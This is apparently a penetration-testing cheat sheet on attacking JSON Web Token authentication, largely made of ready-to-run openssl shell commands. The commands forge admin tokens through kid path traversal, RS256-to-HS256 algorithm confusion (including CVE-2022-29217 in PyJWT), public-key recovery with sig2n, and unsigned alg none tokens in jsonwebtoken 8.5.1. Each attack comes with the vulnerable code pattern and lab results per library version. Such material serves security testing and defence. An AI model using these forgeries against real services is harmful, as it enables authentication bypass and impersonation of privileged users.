# JSON Web Token (JWT)

{% hint style="info" %}
Every technique on this page was reproduced in a lab against real libraries: PyJWT 2.3.0, 2.4.0 and 2.10.1, jsonwebtoken (Node.js) 8.5.1 and 9.0.2. Tokens were forged with the `openssl` commands shown here. Where a version rejects the attack, it is stated.
{% endhint %}

## Forging tokens with openssl

No external tool needed. The HMAC key is given in hex, so any byte sequence (newlines included) can be used as key.

```bash
b64(){ openssl base64 -A | tr '+/' '-_' | tr -d '='; }

h=$(printf '{"alg":"HS256","typ":"JWT"}' | b64)
p=$(printf '{"user":"admin"}' | b64)

#Key from a string
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$(printf 'secret' | xxd -p | tr -d '\n') -binary | b64)

#Key from a file, byte for byte
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$(xxd -p key.bin | tr -d '\n') -binary | b64)

#Empty key
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -hmac "" -binary | b64)

echo "$h.$p.$s"
```

## kid path traversal

When the server loads the HMAC key from a file named after the `kid` header, point it to a file whose content you already know and sign with that content. Accepted by PyJWT 2.10.1 and jsonwebtoken 9.0.2 (it is an application bug, the library is not at fault).

```bash
#Vulnerable pattern
#key = open(os.path.join("keys", header["kid"]), "rb").read()
#jwt.decode(token, key, algorithms=["HS256"])

#Option 1: /dev/null, sign with an empty key
h=$(printf '{"alg":"HS256","typ":"JWT","kid":"../../../../dev/null"}' | b64)
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -hmac "" -binary | b64)

#Option 2: a file with predictable content, for apps that reject an empty key
#/proc/sys/kernel/randomize_va_space contains "2\n" on a default Linux (hex 320a)
h=$(printf '{"alg":"HS256","typ":"JWT","kid":"../../../../proc/sys/kernel/randomize_va_space"}' | b64)
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -mac HMAC -macopt hexkey:320a -binary | b64)
```

## Algorithm confusion (RS256 to HS256)

The server verifies with an RSA public key but also accepts HS256, so the public key is used as HMAC secret.

```bash
#Sign an HS256 token with the public key file as HMAC key
h=$(printf '{"alg":"HS256","typ":"JWT"}' | b64)
p=$(printf '{"user":"admin"}' | b64)
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$(xxd -p pub.pem | tr -d '\n') -binary | b64)
echo "$h.$p.$s"
```

Results per library:

* **jsonwebtoken 8.5.1**: accepted only if the app lists both families, as in `jwt.verify(token, pub, {algorithms: ['RS256','HS256']})`. Without the `algorithms` option it is rejected (`invalid algorithm`).
* **jsonwebtoken 9.0.2**: rejected (`secretOrPublicKey must be a symmetric key when using HS256`).
* **PyJWT 2.3.0 and 2.10.1**: rejected for PEM keys (`The specified key is an asymmetric key`).
* The key must match byte for byte what the server loads. The same key without its trailing newline was rejected (`invalid signature`). If it fails, try with and without the final `\n`.

### PyJWT <= 2.3.0: OpenSSH-format keys (CVE-2022-29217)

The PEM check in PyJWT does not recognize keys in OpenSSH format (`ssh-ed25519 AAAA...`). If the app accepts every algorithm, the public key works as HMAC secret. Accepted in 2.3.0, rejected in 2.4.0.

```bash
#Vulnerable pattern
#jwt.decode(token, pub, algorithms=jwt.algorithms.get_default_algorithms())

#ed.pub is the server public key: ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI...
s=$(printf '%s.%s' "$h" "$p" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$(xxd -p ed.pub | tr -d '\n') -binary | b64)
```

### Recovering the RSA public key from two tokens

The public key is not always published. It can be computed from two different tokens signed with the same RS256 key.

```bash
docker run --rm portswigger/sig2n <token1> <token2>

#Output
#Found n with multiplier 1:
#    Base64 encoded x509 key: LS0tLS1CRUdJTiBQVUJMSUMgS0VZ...
#    Tampered JWT: eyJhbGciOiJIUzI1NiIs...
#    Base64 encoded pkcs1 key: LS0tLS1CRUdJTiBSU0EgUFVCTElD...
#    Tampered JWT: eyJhbGciOiJIUzI1NiIs...

#Send each "Tampered JWT". The one the server accepts tells you the key format in use
echo 'LS0tLS1CRUdJTiBQVUJMSUMgS0VZ...' | base64 -d > pub.pem
#Then forge your own token with pub.pem as shown above
```

In the lab the recovered x509 key was byte-identical to the original `pub.pem`, and a token forged from it was accepted by jsonwebtoken 8.5.1. The image is amd64 only, on ARM it runs emulated and takes a few seconds for 2048-bit keys.

## alg none when the key lookup fails (jsonwebtoken < 9)

In jsonwebtoken 8.5.1 an unsigned token is accepted when the key passed to `verify` is `undefined`, `null` or an empty string. This happens when the app resolves the key dynamically (by `kid`, tenant, issuer) and the lookup returns nothing.

```bash
#Vulnerable pattern
#jwt.verify(token, keys[header.kid])   -> keys[header.kid] is undefined for an unknown kid

h=$(printf '{"alg":"none","typ":"JWT","kid":"does-not-exist"}' | b64)
p=$(printf '{"user":"admin"}' | b64)
echo "$h.$p."
```

* jsonwebtoken 8.5.1: accepted with `undefined`, `null` and `""`. Rejected when a real key is passed (`jwt signature is required`).
* jsonwebtoken 9.0.2: rejected (`please specify "none" in "algorithms" to verify unsigned tokens`).
* PyJWT 2.3.0 and 2.10.1: rejected even when the app takes the algorithm from the token header and a key is set (`When alg = "none", key value must be None`).
